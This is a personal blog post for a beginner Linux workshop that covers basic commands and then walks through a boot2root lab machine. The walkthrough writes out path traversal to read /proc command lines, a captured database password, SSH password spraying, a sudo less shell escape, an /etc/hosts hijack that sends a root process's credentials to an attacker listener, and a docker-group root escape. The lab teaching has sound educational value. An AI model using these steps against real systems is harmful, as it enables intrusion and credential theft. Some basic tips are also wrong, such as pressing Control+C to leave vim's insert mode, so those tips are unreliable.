---
title: "Linux Workshop 26Dec"
description: A quick writeup for my Linux Workshop 
date: 2026-12-25T19:42:22-05:00
image: 
tags:
    - Linux
categories:
    - Personal-Research
comments: false
---

Welp turns out I am speaker of a Linux Introduction Workshop. Since the audience are mainly beginners, I will focus on the most important few concepts that you will use and reuse your whole life. I hope that you will find this blog useful, but remember to keep learning as the blog post just scratches the surface of what Linux can do!
## File System Navigation
1. List directories
```sh
ls 
```
Output:
```
Dockerfile  extract_netbox_csv.py  wic3005-Enterprise-Network-Design
```
We use `-l` to get more information about the files and directories, eg when it is created and permissions.
```sh
ls -l
total 44
-rw-rw-r-- 1 kali kali  8099 Dec 24 04:07 Dockerfile
-rw-r--r-- 1 kali kali 29820 Dec 24 01:51 extract_netbox_csv.py
drwxrwxr-x 9 kali kali  4096 Dec 20 05:41 wic3005-Enterprise-Network-Design
```
Use `-a` to reveal hidden directories!
```sh
ls -a 
.  ..  Dockerfile  extract_netbox_csv.py  .gitignore  wic3005-Enterprise-Network-Design
```
2. Primer on permissions: We can easily decode file permissions from the output of `-l`. 
	1. User permissions can be divided into 3, read, write and execute. The function of each is pretty clear. Eg. A user may be able to read a file and execute a file but the user cannot write to it.
	2. There are 3 "categories" of user access, owner, group and world. Owner is the owner of the file. Group is the a logical container of users. (In this case, it is a user-group.) World refers to all users in the system.
```
<filetype><permissions> <hardlinknumber> <user owner> <group owner>  <filesize> <timestamp> <file>
-rw-rw-r-- 1 kali kali  8099 Dec 24 04:07 Dockerfile
-rw-r--r-- 1 kali kali 29820 Dec 24 01:51 extract_netbox_csv.py
-rw-rw-r-- 1 kali kali     0 Dec 24 08:47 .gitignore
-rwxrwxr-x 1 kali kali     4 Dec 24 08:53 test.sh
```
- `-`: File type. Can be directory `d` or normal file `-`
- `Dockerfile`: Owner can read and write to it, user group can read and write to it and other users can read.
- `test.sh`: Owners and users belonging to the owner group can read, write and execute the file. Other users can only read and execute the file.
3. You can research more on `chmod` which is used to change file permissions and `chown` which is used to change file/directory ownership.
4. To change directories,
```sh
cd <destination>
cd /tmp
cd .. # Go up one directory
cd ~ # Go to home
cd ~bob # Go to home of bob usually /home/bob/
```
5. To create new directory,
```sh
mkdir <name>
```
6. To copy a file,
```sh
cp <source> <destination>
```
7. To move a file,
```sh
mv <source> <destination>
```
8. To delete a file,
```sh
rm <filename>
```
9. To learn more about a command, use `man`
```sh
man <command>
man cp
```
## File Manipulation
1. To show the contents of a file,
```sh
cat file.txt
```
2. Moving on, we focus on file editing.  I would be using the text editor `vim`. To create a new file/ edit an existing file, use
```sh
vim <filename>
vim hello.txt
```
3. To insert text, press key `i`. You would enter editing mode.
4. To escape editing mode, press `Control+C`
5. To write to vim, type `:w`
6. To close vim, type `:q`
7. Grep is a very very useful way to filter strings in a file
```sh
grep password file.txt
```
Output:
```
password:veryImp0rt1ntP@@S
```
## Networking
1. To list IP addresses,
```sh
ip a
```
Output:
```
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host noprefixroute 
       valid_lft forever preferred_lft forever
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000
    link/ether 00:0c:29:61:82:3b brd ff:ff:ff:ff:ff:ff
    inet 192.168.235.129/24 brd 192.168.235.255 scope global dynamic noprefixroute eth0
       valid_lft 1570sec preferred_lft 1570se
```
- This machine has two interfaces.
- First interface is loopback and has IPv4 address `127.0.0.1`
- Second interface is ethernet 0 and has IPv4 address `192.168.235.129`. 
2. To list listening ports,
```sh
ss -tlnp # only works on Ubuntu I believe
```
- Alternative `netstat`
Output:
```
State                 Recv-Q                Send-Q                               Local Address:Port                               Peer Address:Port               Process                                          
LISTEN                0                     5                                          0.0.0.0:8000                                    0.0.0.0:*                   users:(("python3",pid=5983,fd=3))
```
- Process `5983` is listening for connections from anywhere at port 8000.
## System Administration
1. To list running processes,
```sh
ps aux
```
Output:
```
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
<SNIP>
root        5368  0.0  0.0      0     0 ?        I    20:03   0:00 [kworker/6:0-events]
kali        5498  0.3  0.1  10856  7064 pts/1    Ss   20:03   0:00 /usr/bin/zsh
kali        5983  0.0  0.3  32356 19796 pts/1    S+   20:03   0:00 python3 -m http.server
root        6312  0.0  0.0      0     0 ?        I    20:04   0:00 [kworker/4:0-mm_percpu_wq]
kali        6511  0.0  0.0   9548  4576 pts/0    R+   20:05   0:00 ps aux
```
- Someone opened a simple HTTP server using python. It has process ID 5983. We can see that this process is created by `kali` user.
2. Root is a default user and has the highest privilege in any system. To execute command as root, we can use `sudo`
```sh
sudo <command>

echo "I was here" > /root/flag.txt # Fail
sudo echo "I was here" > /root/flag.txt # Success
```
- We have to be part of the `sudoers` group or explicitly allowed to do so in `/etc/sudoers`
3. To list our sudo privileges,
```sh
sudo -l
```
Output:
```
[sudo] password for normaluser: 
Matching Defaults entries for normaluser on kali:
	env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin,
	use_pty

User normaluser may run the following commands on kali:
	(ALL : ALL) ALL
```
- The important section (for now) is the last part `(ALL : ALL) ALL`. This means that we can run all commands as ANY user and group on the machine. This includes root!
4. To create scheduled tasks, we can use cron jobs or systemd. These are left as exercise for the reader.
5. We can interact with HTTP server in the command line too. Very useful for quick debugging.
```sh
curl <url>
curl https://google.com
```
6. To search the file system for a certain file, use `find`
```sh
find /home/ -name password.txt # Find files that has the name password.txt
find /home/ -user john # Find files owned by user john
```
7. To get information of the current user (uid, gid, groups etc),
```
id
```
Output:
```
uid=1009(jack) gid=1009(jack) groups=1009(jack)
```

## Boot2Root Walkthrough
### Reconnaissance
1. As we learnt, IP address and port number is used to identify data directed to a certain application. Thus, port number is super important
2. `Nmap` is the classic tool to perform host and port scanning. 
	1. You can think of host scanning as pinging the subnet to see what host is online. (Nmap does not necessarily use pinging but that is a story for another day)
```
# Host Scan
nmap -sn -n 192.168.153.0/24
```
Output:
```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-24 20:16 -0500
Nmap scan report for 192.168.153.1
Host is up (0.00061s latency).
MAC Address: 00:50:56:C0:00:01 (VMware)
Nmap scan report for 192.168.153.132
Host is up (0.00061s latency).
MAC Address: 00:0C:29:CF:5C:AD (VMware)
Nmap scan report for 192.168.153.254
Host is up (0.00026s latency).
MAC Address: 00:50:56:ED:FC:1C (VMware)
Nmap scan report for 192.168.153.129
Host is up.
Nmap done: 256 IP addresses (4 hosts up) scanned in 1.96 seconds
```
- There is a high chance that `192.168.153.132` is the correct target host.
3. Let's perform a port scan on the host
```
# Port scan
nmap -Pn -n 192.168.153.132
```
Output:
```
Nmap scan report for 192.168.153.132
Host is up (0.00017s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 00:0C:29:CF:5C:AD (VMware)
```
- Two ports are open, port 22 and 80.
4. A file viewer Web portal is online on port 80.
	![linux-workshop-1.png](linux-workshop-1.png)
5. Here, I would like to emphasize the concept that everything in Linux system is a file. For example, let's say we have an `ps aux` output as follows.
```
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND

kali        5983  0.0  0.3  32356 20196 pts/1    S+   20:03   0:00 python3 -m http.server
```
We can get the command line by reading this file
```
cat /proc/5983/cmdline  
python3-mhttp.server
```
We can retrieve information of the status like this too.
```
cat /proc/5983/status
Name:   python3
Umask:  0002
State:  S (sleeping)
Tgid:   5983
Ngid:   0
Pid:    5983
PPid:   5498
TracerPid:      0
Uid:    1000    1000    1000    1000
Gid:    1000    1000    1000    1000
<SNIP>
```
How do we identify the users in a system? A file of course!
```
cat /etc/passwd      
root:x:0:0:root:/root:/usr/bin/zsh
<SNIP>
mosquitto:x:124:126::/var/lib/mosquitto:/usr/sbin/nologin
inetsim:x:125:127::/var/lib/inetsim:/usr/sbin/nologin
_gvm:x:126:128::/var/lib/openvas:/usr/sbin/nologin
kali:x:1000:1000::/home/kali:/usr/bin/zsh
caddy:x:997:982:Caddy web server:/var/lib/caddy:/usr/sbin/nologin
_dhcpcd:x:981:981:DHCP Client Daemon:/var/lib/dhcpcd:/sbin/nologin
```
6. Let's retrieve the users in the system
![linux-workshop-2.png](linux-workshop-2.png)
7. Then, we bruteforce the PID in the system. I would use a bash loop
```
for i in {100..5000}; do echo $i; curl "http://192.168.153.133/?page=../../../../proc/$i/cmdline" ; done | tee output
grep -a pass output
```
Output:
```
    <h3>Output of: ../../../../proc/974/cmdline</h3><pre>/bin/bash/usr/local/bin/dummy_monitor.sh--db-user=webadmin--db-pass=Shizumu you ni tokete yuku you ni@</pre>    </div>
```
- Wow there is a leaked credential!
6. Next, we will spray credentials against the SSH service
```
ssh webadmin@<ip>
```
- Yay we are in!
Output:
```
webadmin@mycorpo:~$ id
uid=1008(webadmin) gid=1008(webadmin) groups=1008(webadmin)
```
### Shell as webadmin
1. Let's check networking information. First, list IP addresses.
```
ip a
```
Output:
```
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host noprefixroute 
       valid_lft forever preferred_lft forever
2: docker0: <NO-CARRIER,BROADCAST,MULTICAST,UP> mtu 1500 qdisc noqueue state DOWN group default 
    link/ether 8e:e8:a1:c9:77:90 brd ff:ff:ff:ff:ff:ff
    inet 172.17.0.1/16 brd 172.17.255.255 scope global docker0
       valid_lft forever preferred_lft forever
3: ens33: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000
    link/ether 00:0c:29:a3:7d:27 brd ff:ff:ff:ff:ff:ff
    inet 192.168.153.133/24 metric 100 brd 192.168.153.255 scope global dynamic ens33
       valid_lft 1272sec preferred_lft 1272sec
    inet6 fe80::20c:29ff:fea3:7d27/64 scope link proto kernel_ll 
       valid_lft forever preferred_lft forever
```
- One additional interface found: `docker0`. This indicates that docker is installed on the system.
2. Check listening ports. Any ports that only accepts localhost connection is suspicious.
```
ss -tlnp
```
Output:
```
State                    Recv-Q                   Send-Q                                     Local Address:Port                                      Peer Address:Port                   Process                   
LISTEN                   0                        4096                                          127.0.0.54:53                                             0.0.0.0:*                                                
LISTEN                   0                        4096                                       127.0.0.53%lo:53                                             0.0.0.0:*                                                
LISTEN                   0                        4096                                           127.0.0.1:46053                                          0.0.0.0:*                                                
LISTEN                   0                        4096                                             0.0.0.0:22                                             0.0.0.0:*                                                
LISTEN                   0                        4096                                                [::]:22                                                [::]:*                                                
LISTEN                   0                        511                                                    *:80                                                   *:*   
```
- Process `127.0.0.1:46053` is interesting.
3. Check running processes
```
ps aux
```
Output:
```
<SNIP>
root         623  0.0  0.2 345028  9776 ?        SLsl 08:22   0:00 /usr/sbin/multipathd -d -s
systemd+     638  5.4  0.4  22448 14672 ?        Ss   08:22   0:21 /usr/lib/systemd/systemd-resolved
root         641  0.1  0.4  41664 15508 ?        Ss   08:22   0:00 /usr/lib/systemd/systemd-udevd
root         645  0.0  0.0      0     0 ?        S    08:22   0:00 [psimon]
root         731  0.0  0.0      0     0 ?        S    08:22   0:00 [jbd2/sda2-8]
root         732  0.0  0.0      0     0 ?        I<   08:22   0:00 [kworker/R-ext4-rsv-conversion]
root         734  0.0  0.0      0     0 ?        S    08:22   0:00 [irq/16-vmwgfx]
root         735  0.0  0.0      0     0 ?        I<   08:22   0:00 [kworker/R-ttm]
systemd+     855  0.0  0.3  21448 12324 ?        Ss   08:22   0:00 /usr/lib/systemd/systemd-networkd
root         927  0.0  0.0      0     0 ?        I<   08:22   0:00 [kworker/R-cfg80211]
root         979  0.0  0.7 177852 24568 ?        Ss   08:22   0:00 /usr/sbin/apache2 -k start -DFOREGROUND
root         981  0.0  0.0   2888  1952 ?        Ss   08:22   0:00 /bin/sh /usr/lib/systemd/scripts/chronyd-starter.sh -n -F 1
message+     982  0.0  0.1   8824  5500 ?        Ss   08:22   0:00 @dbus-daemon --system --address=systemd: --nofork --nopidfile --systemd-activation --syslog-only
www-data     984  0.0  0.1   4948  3884 ?        Ss   08:22   0:00 /bin/bash /usr/local/bin/dummy_monitor.sh --db-user=webadmin --db-pass=Shizumu you ni tokete yuku you ni@
root         987  3.0  0.1   4948  3488 ?        Ss   08:22   0:11 /bin/bash /usr/local/bin/internal_service.sh
root         989  0.0  0.8  44120 29876 ?        Ss   08:22   0:00 /usr/bin/python3 /usr/bin/networkd-dispatcher --run-startup-triggers
root         992  0.2  1.2 1812656 42136 ?       Ssl  08:22   0:00 /usr/lib/snapd/snapd
root         993  0.0  0.2  18468  9516 ?        Ss   08:22   0:00 /usr/lib/systemd/systemd-logind
www-data    1005  0.0  0.2  17652  7996 ?        S    08:22   0:00 sleep 3600
root        1029  0.0  0.0   5492  2752 tty1     Ss+  08:22   0:00 /usr/sbin/agetty --noreset --noclear --issue-file=/etc/issue:/etc/issue.d:/run/issue.d:/usr/lib/issue.d - linux
root        1057  0.0  0.9 123488 32648 ?        Ssl  08:22   0:00 /usr/bin/python3 /usr/share/unattended-upgrades/unattended-upgrade-shutdown --wait-for-signal
_chrony     1062  0.0  0.1  20424  6240 ?        S    08:22   0:00 /usr/sbin/chronyd -n -F 1
root        1066  0.1  1.5 1793416 51888 ?       Ssl  08:22   0:00 /usr/bin/containerd
_chrony     1067  0.0  0.0  12096  2340 ?        S    08:22   0:00 /usr/sbin/chronyd -n -F 1
www-data    1189  0.0  0.3 178528 10624 ?        S    08:22   0:00 /usr/sbin/apache2 -k start -DFOREGROUND
www-data    1190  0.0  0.3 178528 10624 ?        S    08:22   0:00 /usr/sbin/apache2 -k start -DFOREGROUND
www-data    1193  0.0  0.3 178528 10624 ?        S    08:22   0:00 /usr/sbin/apache2 -k start -DFOREGROUND
www-data    1199  0.0  0.3 178528 10624 ?        S    08:22   0:00 /usr/sbin/apache2 -k start -DFOREGROUND
www-data    1200  0.0  0.3 178528 10624 ?        S    08:22   0:00 /usr/sbin/apache2 -k start -DFOREGROUND
root        1260  0.1  2.4 1907048 83084 ?       Ssl  08:22   0:00 /usr/bin/dockerd -H fd:// --containerd=/run/containerd/containerd.sock
root       59368  0.0  0.2  10748  7840 ?        Ss   08:27   0:00 sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups
root       59374  0.0  0.3  18532 12316 ?        Ss   08:27   0:00 sshd-session: webadmin [priv]
webadmin   62260  0.1  0.3  22460 12916 ?        Ss   08:27   0:00 /usr/lib/systemd/systemd --user
webadmin   62267  0.0  0.1  23020  4104 ?        S    08:27   0:00 (sd-pam)
webadmin   62358  0.1  0.2  18692  7752 ?        S    08:27   0:00 sshd-session: webadmin@pts/0
webadmin   62361  0.0  0.1   6280  5540 pts/0    Ss   08:27   0:00 -bash
root       66211  0.0  0.0      0     0 ?        I    08:27   0:00 [kworker/0:0-cgroup_free]
webadmin   76746  0.0  0.1   7212  4480 pts/0    R+   08:28   0:00 ps aux
```
- `www-data     984  0.0  0.1   4948  3884 ?        Ss   08:22   0:00 /bin/bash /usr/local/bin/dummy_monitor.sh --db-user=webadmin --db-pass=Shizumu you ni tokete yuku you ni@` is interesting. We can see that credentials were leaked here.
- `root         987  3.0  0.1   4948  3488 ?        Ss   08:22   0:11 /bin/bash /usr/local/bin/internal_service.sh`: This is also interesting because root is executing a shell script long term.
4. List our sudo privileges.
```
sudo -l
```
Output:
```
User webadmin may run the following commands on mycorpo:
    (jack : jack) /usr/bin/less
```
- This means we can execute `less` as the user `jack`
5. Out of all the information we collected, `sudo -l` is the most interesting. This is a classic example of a misconfigured sudo privilege. We can refer to [GTFOBins](https://gtfobins.org/gtfobins/less/) to learn about this privilege escalation opportunity.
6. To execute less as jack,
```
sudo -u jack less /etc/hosts
```
Then, type press `!bash`
```
jack@mycorpo:/home/webadmin$ id
uid=1009(jack) gid=1009(jack) groups=1009(jack)
```
- Yay we are jack now!
### Shell as jack
1. We will skip running `ip a`, `ss -tlnp` and `ps aux` because they are the same for the same host.
2. Sudo privileges
```
sudo -l
```
Output:
```
User jack may run the following commands on mycorpo:
    (ALL) NOPASSWD: /usr/bin/cp /home/jack/hosts /etc/hosts
```
- Looks like `jack` can run this specific command only as any user. No password is needed also. But why? Suspicious.
2. Let's learn more about `root         987  3.0  0.1   4948  3488 ?        Ss   08:22   0:11 /bin/bash /usr/local/bin/internal_service.sh` from `ps aux` output.
```
cat /usr/local/bin/internal_service.sh
```
Output:
```
#!/bin/bash
while true; do
    curl -k /root/curl_auth http://dev.superman.local:8045
done
```
- Interesting. The machine is trying to curl `dev.superman.local`
3. `/etc/hosts` is used as local DNS cache. In other words, if we want to able to link `batman.local` to `127.0.0.1`, we should write it in `/etc/hosts`. For example,
When we add this to `/etc/hosts`,
```
tail -n 1 /etc/hosts
127.0.0.1       batman.local
```
Any future request to batman.local is sent to 127.0.0.1.
```
curl http://batman.local -v
* Host batman.local:80 was resolved.
* IPv6: (none)
* IPv4: 127.0.0.1
*   Trying 127.0.0.1:80...
* connect to 127.0.0.1 port 80 from 127.0.0.1 port 45762 failed: Connection refused
* Failed to connect to batman.local port 80 after 1 ms: Could not connect to server
* closing connection #0
curl: (7) Failed to connect to batman.local port 80 after 1 ms: Could not connect to server
```
4. In this case, let's redirect the HTTP request to our attacker machine. Let's replace the `/etc/hosts` on the target machine.
```
cp /etc/hosts /home/jack/hosts
echo "192.168.153.129 dev.superman.local" >> /home/jack/hosts 
sudo /usr/bin/cp /home/jack/hosts /etc/hosts
```
Output:
```
nc -lvnp 8045
listening on [any] 8045 ...
connect to [192.168.153.129] from (UNKNOWN) [192.168.153.133] 52880
GET / HTTP/1.1
Host: dev.superman.local:8045
Authorization: Basic YmlnYm9zczpTeXNBZG1pblNlY3JldDk5IQ==
User-Agent: curl/8.18.0
Accept: */*
```
To base64 decode it,
```
echo -n "YmlnYm9zczpTeXNBZG1pblNlY3JldDk5IQ==" | base64 -d
```
Output:
```
bigboss:SysAdminSecret99!
```
5. We can start spraying passwords. 
First, get all possible usernames
```
cat /etc/passwd | cut -d ':' -f 1
root
daemon
bin
sys
sync
games
man
lp
mail
news
uucp
proxy
www-data
backup
list
irc
_apt
nobody
systemd-network
dhcpcd
messagebus
systemd-resolve
_chrony
usbmux
polkitd
setup
sshd
dnsmasq
john
superman
paul
zendaya
lisan
titor
qwerty
webadmin
jack
sysadmin
```
Bruteforce the SSH password. You can use hydra etc if you want.
```
ssh sysadmin@192.168.153.133
```
### Shell as sysadmin
1. Let's check ID
```
id
```
Output:
```
uid=1010(sysadmin) gid=1010(sysadmin) groups=1010(sysadmin),104(docker)
```
2. This immediately raises alarm because docker group membership is a very popular [privilege escalation vector.](https://hacktricks.wiki/en/linux-hardening/user-information/interesting-groups-linux-pe/index.html)
First, list available images.
```
docker images   i Info →   U  In Use
IMAGE           ID             DISK USAGE   CONTENT SIZE   EXTRA
alpine:latest   deacde40308b       13.1MB         3.97MB 
```

```
docker run -it --rm -v /:/mnt alpine:latest sh 
```
- Basically we create a docker container that mounts the current file system into the container itself.
- We can reach the actual file system root at `/mnt`
Output:
```
/mnt/root # ls
curl_auth  flag.txt   setup.sh   snap
```
- Yay we are root!